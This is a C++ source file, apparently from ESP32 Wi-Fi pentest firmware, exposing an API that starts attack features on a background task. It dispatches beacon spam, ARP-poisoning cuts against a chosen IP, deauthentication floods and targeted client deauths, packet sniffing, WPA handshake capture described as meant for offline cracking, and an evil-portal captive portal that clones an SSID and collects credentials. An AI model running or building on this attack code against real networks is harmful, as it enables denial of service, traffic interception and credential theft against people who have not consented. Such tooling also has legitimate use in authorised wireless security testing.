#include "wifi_api.h"
#include "core/radio_mem.h" // radioHasMemForWifi() — the DMA guard the menu paths use
#include <ArduinoJson.h>
#include <globals.h>

// Attack entrypoints defined in modules/wifi/wifi_atks.cpp (not in its header).
#if !defined(LITE_VERSION)
extern void beaconSpamSingle(String baseSSID);
extern void beaconSpamList(const char list[]); // walks a \n-separated SSID list once
extern const char Beacons[];                   // "Funny SSID" template (~50 names)
extern const char rickrollssids[];             // "Ricky Roll" template (8 lyric lines)
extern char *randomSSID();
extern bool wifi_atk_setWifi(bool blocking); // APSTA + attacker soft-AP; raw-TX prerequisite
extern void runDeauthAll(uint8_t *targetMAC, int channel); // self-sets deauth mode + cleans up
extern int getAPChannel(const uint8_t *target_bssid, bool *found);
#include "modules/wifi/scan_hosts.h"                  // Host
extern void stationDeauth(Host host, const uint8_t *apBssidIn); // deauth one client; self-sets mode
#include "modules/wifi/netcut.h"      // headless single-target ARP cut
#include "modules/wifi/sniffer.h"     // headless pcap sniffer / handshake capture
#include "modules/wifi/evil_portal.h" // headless background captive portal
#endif

// Features the runner can start. Extend as each phase lands.
static bool isKnownFeature(const String &f) {
#if !defined(LITE_VERSION)
    return f == "beacon_spam" || f == "netcut" || f == "deauth_flood" || f == "deauth_target" ||
           f == "sniffer" || f == "handshake" || f == "evil_portal";
#else
    return false;
#endif
}

volatile bool wifiApiActive = false;
static String s_feature, s_arg1, s_arg2;
static String s_running = "";
static TaskHandle_t s_task = NULL;

// Dedicated stop flag for the companion-API features. EscPress/returnToMenu are
// NOT reliable here: the main loop sits in the menu and clears both every frame
// (main.cpp:100, main_menu.cpp:48), so a feature on the API task can miss them.
// Only wifiApiStart (clear) and wifiApiStop (set) touch this.
static volatile bool s_stopReq = false;
bool wifiApiStopRequested() { return s_stopReq; }

static void wifiApiTaskRunner(void *pv) {
    s_stopReq = false;
    EscPress = false;
    returnToMenu = false;
    s_running = s_feature;

#if !defined(LITE_VERSION)
    if (s_feature == "beacon_spam") {
        // Raw 802.11 TX needs WiFi up in APSTA first; the menu path does this via
        // wifi_atk_setWifi() but the API runner skipped it -> esp_wifi_80211_tx
        // crashed (LoadProhibited). Non-blocking so a failed AP-start can't wedge
        // this headless task. arg1 = SSID to broadcast; empty -> a random one.
        if (wifi_atk_setWifi(false)) {
            // Firmware templates mirror the on-device menu. beaconSpamList() walks its
            // list once, so loop it until stop; beaconSpamSingle() already loops forever.
            if (s_arg1 == "funny")
                while (!wifiApiStopRequested() && !returnToMenu) beaconSpamList(Beacons);
            else if (s_arg1 == "ricky")
                while (!wifiApiStopRequested() && !returnToMenu) beaconSpamList(rickrollssids);
            else if (s_arg1 != "") beaconSpamSingle(s_arg1); // single base SSID (name + counter)
            else beaconSpamSingle(String(randomSSID()));     // random
        }
    } else if (s_feature == "netcut") {
        // arg1 = target IP. Poisons only that host until stop, then restores.
        netcutApiCutTarget(s_arg1);
    } else if (s_feature == "deauth_flood") {
        // arg1 = AP BSSID "AA:BB:CC:DD:EE:FF". Deauths THAT AP's clients (targeted,
        // not an indiscriminate flood). runDeauthAll self-manages wifi mode + cleanup
        // and its loop now also honors returnToMenu (deauther.cpp) so stop works.
        uint8_t bssid[6];
        if (sscanf(s_arg1.c_str(), "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
                   &bssid[0], &bssid[1], &bssid[2], &bssid[3], &bssid[4], &bssid[5]) == 6) {
            bool found = false;
            int ch = getAPChannel(bssid, &found);
            if (found) runDeauthAll(bssid, ch);
            else Serial.println("[deauth_flood] BSSID not found on air");
        } else {
            Serial.println("[deauth_flood] bad BSSID arg (need AA:BB:CC:DD:EE:FF)");
        }
    } else if (s_feature == "deauth_target") {
        // arg1 = client/station MAC to kick; arg2 = optional AP BSSID it's on.
        // stationDeauth self-manages wifi mode + cleanup; its loop now honors the
        // API stop flag, and its input-validation displayError is non-blocking on
        // this task (display.cpp skips the key-wait while a feature runs).
        Host h;
        h.mac = s_arg1;
        uint8_t ap[6];
        bool haveAp = sscanf(s_arg2.c_str(), "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
                             &ap[0], &ap[1], &ap[2], &ap[3], &ap[4], &ap[5]) == 6;
        stationDeauth(h, haveAp ? ap : nullptr);
    } else if (s_feature == "sniffer") {
        // Full pcap capture to SD (or HandshakesOnly if no SD). Channel-hops; writes
        // until `wifi stop`. sniffer_api_start tears down WiFi first + exits on the flag.
        sniffer_api_start(/*handshakeOnly=*/false);
    } else if (s_feature == "handshake") {
        // Same sniffer, forced to HandshakesOnly — captures WPA EAPOL (M1-M4) for
        // offline cracking. (Pairs with deauth_target to force a reassociation.)
        sniffer_api_start(/*handshakeOnly=*/true);
    } else if (s_feature == "evil_portal") {
        // arg1 = AP SSID to clone (empty -> "Free Wifi"); arg2 = channel (default 6).
        // Background captive portal; captured creds surface via the app's vault.
        int ch = s_arg2.length() ? s_arg2.toInt() : 6;
        if (ch < 1 || ch > 14) ch = 6;
        evilPortalApiStart(s_arg1, (uint8_t)ch);
    }
#endif

    s_running = "";
    wifiApiActive = false;
    s_task = NULL;
    vTaskDelete(NULL);
}

bool wifiApiStart(const String &feature, const String &a1, const String &a2) {
    if (!isKnownFeature(feature)) return false;
    if (!radioPrepareForOp()) return false; // stop any previous feature + DMA guard
    s_feature = feature;
    s_arg1 = a1;
    s_arg2 = a2;
    wifiApiActive = true;
    if (xTaskCreatePinnedToCore(wifiApiTaskRunner, "wifiapi", 8192, NULL, 1, &s_task, 1) != pdPASS) {
        wifiApiActive = false;
        return false;
    }
    return true;
}

void wifiApiStop() {
    if (!wifiApiActive) return;
    s_stopReq = true;   // the reliable signal the feature loops poll
    EscPress = true;    // kept for menu-shared loops that only check these
    returnToMenu = true;
    // Block until the runner task actually exits (it clears wifiApiActive on its
    // way out). Without this join the next op overlaps a still-running feature —
    // e.g. `disconnect` after `netcut` tore the STA out from under the live task
    // and hung the board. shortcut: ~3s cap, raise if a feature needs longer to unwind.
    for (int i = 0; i < 300 && wifiApiActive; i++) vTaskDelay(10 / portTICK_PERIOD_MS);
}

// The single gate every radio op passes through: join any running feature so it
// can't overlap the next op, then refuse (false) if contiguous DMA is too low to
// bring Wi-Fi up safely.
bool radioPrepareForOp() {
    wifiApiStop();
    return radioHasMemForWifi();
}

bool wifiApiActiveFlag() { return wifiApiActive; }

String wifiApiStatusJson() {
    JsonDocument doc;
    doc["state"] = wifiApiActive ? "running" : "idle";
    if (wifiApiActive && s_running != "") doc["feature"] = s_running;
    String out;
    serializeJson(doc, out);
    return out;
}
